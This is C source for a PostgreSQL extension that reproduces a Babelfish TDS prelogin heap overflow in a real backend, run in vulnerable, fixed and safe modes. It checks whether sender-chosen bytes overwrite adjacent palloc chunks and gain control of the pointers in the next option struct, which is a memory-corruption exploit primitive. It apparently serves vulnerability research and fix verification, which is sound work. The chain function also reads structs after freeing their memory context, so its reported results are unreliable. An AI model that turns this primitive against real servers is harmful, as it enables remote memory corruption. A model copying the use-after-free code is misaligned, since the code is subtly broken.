/*
 * tds_probe -- measure the real PostgreSQL 16 palloc consumer for the
 * Babelfish TDS prelogin overflow (CVE-2026-119923).
 *
 * Mirrors the pinned vulnerable path exactly at the consumer boundary:
 *   initStringInfo(&temp->val)          -- palloc(1024), maxlen=1024
 *   TdsGetbytes(prev->val.data, length) -- memcpy(length, packet bytes)
 * with no resize. Adjacent palloc chunks are filled with known canaries so
 * the chosen bytes' destination can be identified in a live backend.
 *
 * Modes: 0 vulnerable, 1 fixed (enlargeStringInfo before memcpy, as in
 * ab820bdd), 2 safe short length (512 bytes into the 1024-byte buffer).
 */
#include "postgres.h"
#include "varatt.h"

#include "fmgr.h"
#include "lib/stringinfo.h"
#include "utils/builtins.h"
#include "utils/memutils.h"

PG_MODULE_MAGIC;

PG_FUNCTION_INFO_V1(tds_probe);

#define NNEIGH 6
#define OBJSZ 1024

static void
fill_canary(unsigned char *p, int idx)
{
	int			i;

	for (i = 0; i < OBJSZ; i++)
		p[i] = (unsigned char) ((i * 13 + idx * 29 + 0x5a) & 0xff);
}

Datum
tds_probe(PG_FUNCTION_ARGS)
{
	int32		length = PG_GETARG_INT32(0);
	bytea	   *payload = PG_GETARG_BYTEA_PP(1);
	int32		mode = PG_GETARG_INT32(2);
	int			payload_len = VARSIZE_ANY_EXHDR(payload);
	unsigned char *wire = (unsigned char *) VARDATA_ANY(payload);
	size_t		copylen = (size_t) length;
	MemoryContext ctx;
	MemoryContext old;
	StringInfoData val;
	unsigned char *base;
	unsigned char *nb[NNEIGH];
	long		nboff[NNEIGH];
	Size		hdr[2];
	unsigned char pre[NNEIGH][OBJSZ];
	StringInfoData out;
	int			i;
	long		per_nb[NNEIGH];
	void	   *data_ptr = NULL;
	void	   *nb0_ptr = NULL;
	long		total_changed = 0;
	long		total_mismatch = 0;
	long		first_off = -1;
	int			first_nb = -1;
	unsigned char first_pre = 0;
	unsigned char first_post = 0;
	unsigned char first_wire = 0;
	Size		maxlen_after;
	int			fixed_mode = (mode == 1);

	if (copylen > (size_t) payload_len)
		copylen = (size_t) payload_len;
	if (length < 0 || mode < 0 || mode > 2)
		ereport(ERROR, (errmsg("length and mode must be non-negative; mode <= 2")));

	ctx = AllocSetContextCreate(CurrentMemoryContext,
								"TdsPreloginProbe",
								ALLOCSET_DEFAULT_SIZES);
	old = MemoryContextSwitchTo(ctx);

	/* Pinned PostgreSQL 16 initStringInfo: exactly palloc(1024). */
	initStringInfo(&val);
	base = (unsigned char *) val.data;
	data_ptr = (void *) val.data;

	/* Public backend API: real allocated chunk space for a palloc(1024). */
	hdr[0] = GetMemoryChunkSpace(val.data);
	hdr[1] = 0;

	/* Real neighbours: six subsequent 1024-byte chunks in this context. */
	for (i = 0; i < NNEIGH; i++)
	{
		nb[i] = (unsigned char *) palloc(OBJSZ);
		nboff[i] = (long) (nb[i] - base);
		fill_canary(nb[i], i);
		memcpy(pre[i], nb[i], OBJSZ);
		if (i == 0)
			nb0_ptr = (void *) nb[0];
	}

	/* Fixed path from ab820bdd: resize before the copy. */
	if (fixed_mode)
	{
		enlargeStringInfo(&val, (int) copylen);
		base = (unsigned char *) val.data;
	}
	maxlen_after = val.maxlen;

	/* TdsGetbytes consumer: sender length, sender bytes, no bounds. */
	memcpy(val.data, wire, copylen);

	for (i = 0; i < NNEIGH; i++)
	{
		int			j;

		per_nb[i] = 0;
		for (j = 0; j < OBJSZ; j++)
		{
			long		dst = nboff[i] + j;

			if (nb[i][j] == pre[i][j])
				continue;
			per_nb[i]++;
			total_changed++;
			if (dst >= 0 && dst < (long) copylen &&
				nb[i][j] != wire[dst])
				total_mismatch++;
			if (first_off < 0)
			{
				first_off = dst;
				first_nb = i;
				first_pre = pre[i][j];
				first_post = nb[i][j];
				first_wire = (dst >= 0 && dst < (long) copylen) ? wire[dst] : 0;
			}
		}
	}

	MemoryContextSwitchTo(old);
	MemoryContextDelete(ctx);

	initStringInfo(&out);
	appendStringInfo(&out,
					 "mode=%s length=%d payload_len=%d copy=%zu "
					 "initial_maxlen=1024 final_maxlen=%zu "
					 "chunk_space=%zu data=%p nb0=%p\n",
					 mode == 0 ? "vuln" : (fixed_mode ? "fixed" : "safe"),
					 length, payload_len, copylen, maxlen_after,
					 hdr[0], data_ptr, nb0_ptr);
	for (i = 0; i < NNEIGH; i++)
		appendStringInfo(&out, "neighbor[%d] off=%ld changed=%ld\n",
						 i, nboff[i], per_nb[i]);
	appendStringInfo(&out,
					 "total_changed=%ld chosen_byte_mismatch=%ld "
					 "first_changed_off=%ld first_nb=%d "
					 "pre=%02x post=%02x wire=%02x verdict=%s\n",
					 total_changed, total_mismatch, first_off, first_nb,
					 first_pre, first_post, first_wire,
					 (mode == 0 && total_changed > 0 && total_mismatch == 0) ?
					 "CHOSEN_BYTES_IN_REAL_PALLOC" :
					 (mode != 0 && total_changed == 0) ? "PASS" : "FAIL");

	PG_RETURN_TEXT_P(cstring_to_text(out.data));
}

/*
 * tds_probe_chain -- same consumer, but with the real ParsePreLoginRequest
 * allocation order: palloc0(PreLoginOption) then initStringInfo() per option.
 * The next option struct is therefore the genuine adjacent palloc object
 * after the first option's 1024-byte value buffer.
 */
PG_FUNCTION_INFO_V1(tds_probe_chain);

#define NOPTS 5

typedef struct ProbePreLoginOption
{
	int8		token;
	uint16		offset;
	uint16		length;
	StringInfoData val;
	struct ProbePreLoginOption *next;
} ProbePreLoginOption;

Datum
tds_probe_chain(PG_FUNCTION_ARGS)
{
	int32		length = PG_GETARG_INT32(0);
	bytea	   *payload = PG_GETARG_BYTEA_PP(1);
	int32		mode = PG_GETARG_INT32(2);
	int			payload_len = VARSIZE_ANY_EXHDR(payload);
	unsigned char *wire = (unsigned char *) VARDATA_ANY(payload);
	size_t		copylen = (size_t) length;
	MemoryContext ctx;
	MemoryContext old;
	ProbePreLoginOption *opt[NOPTS];
	unsigned char *base;
	long		struct_off[NOPTS];
	long		valdata_off[NOPTS];
	long		next_off[NOPTS];
	char	   *valdata_before[NOPTS];
	void	   *next_before[NOPTS];
	int			valdata_match[NOPTS];
	int			next_match[NOPTS];
	StringInfoData out;
	int			i;
	int			k;
	int			changed_opts = 0;
	const char *verdict;

	if (copylen > (size_t) payload_len)
		copylen = (size_t) payload_len;

	ctx = AllocSetContextCreate(CurrentMemoryContext,
								"TdsPreloginChainProbe",
								ALLOCSET_DEFAULT_SIZES);
	old = MemoryContextSwitchTo(ctx);

	for (i = 0; i < NOPTS; i++)
	{
		opt[i] = (ProbePreLoginOption *) palloc0(sizeof(ProbePreLoginOption));
		opt[i]->token = (int8) i;
		initStringInfo(&opt[i]->val);
		if (i > 0)
			opt[i - 1]->next = opt[i];
	}
	base = (unsigned char *) opt[0]->val.data;

	for (i = 0; i < NOPTS; i++)
	{
		struct_off[i] = (char *) opt[i] - (char *) base;
		valdata_off[i] = struct_off[i] +
			offsetof(ProbePreLoginOption, val.data);
		next_off[i] = struct_off[i] +
			offsetof(ProbePreLoginOption, next);
		valdata_before[i] = opt[i]->val.data;
		next_before[i] = opt[i]->next;
	}

	/* Fixed path: enlarge before writing, as in ab820bdd. */
	if (mode == 1)
	{
		enlargeStringInfo(&opt[0]->val, (int) copylen);
		base = (unsigned char *) opt[0]->val.data;
		for (i = 0; i < NOPTS; i++)
		{
			struct_off[i] = (char *) opt[i] - (char *) base;
			valdata_off[i] = struct_off[i] +
				offsetof(ProbePreLoginOption, val.data);
			next_off[i] = struct_off[i] +
				offsetof(ProbePreLoginOption, next);
		}
	}

	/* TdsGetbytes: sender length and sender bytes into val.data. */
	memcpy(opt[0]->val.data, wire, copylen);

	for (i = 0; i < NOPTS; i++)
	{
		valdata_match[i] = 0;
		next_match[i] = 0;
		for (k = 0; k < (int) sizeof(char *); k++)
		{
			long		d1 = valdata_off[i] + k;
			long		d2 = next_off[i] + k;

			if (d1 >= 0 && d1 < (long) copylen &&
				((unsigned char *) &opt[i]->val.data)[k] == wire[d1])
				valdata_match[i]++;
			if (d2 >= 0 && d2 < (long) copylen &&
				((unsigned char *) &opt[i]->next)[k] == wire[d2])
				next_match[i]++;
		}
		if (valdata_match[i] > 0 || next_match[i] > 0)
			changed_opts++;
	}

	MemoryContextSwitchTo(old);
	MemoryContextDelete(ctx);

	initStringInfo(&out);
	appendStringInfo(&out,
					 "chain mode=%s length=%d copy=%zu maxlen=%d "
					 "opts=%d changed_opts=%d\n",
					 mode == 0 ? "vuln" : "fixed",
					 length, copylen, opt[0]->val.maxlen, NOPTS, changed_opts);
	for (i = 0; i < NOPTS; i++)
		appendStringInfo(&out,
						 "chain_opt[%d] struct_off=%ld valdata_off=%ld "
						 "next_off=%ld valdata_before=%p valdata_after=%p "
						 "valdata_match=%d next_before=%p next_after=%p "
						 "next_match=%d\n",
						 i, struct_off[i], valdata_off[i], next_off[i],
						 valdata_before[i], opt[i]->val.data,
						 valdata_match[i], next_before[i], opt[i]->next,
						 next_match[i]);
	verdict = (mode == 0 && valdata_match[1] == (int) sizeof(char *)) ?
		"POINTER_CONTROL_IN_REAL_PALLOC" :
		(mode != 0 && changed_opts == 0) ? "PASS" : "FAIL";
	appendStringInfo(&out, "chain verdict=%s\n", verdict);

	PG_RETURN_TEXT_P(cstring_to_text(out.data));
}
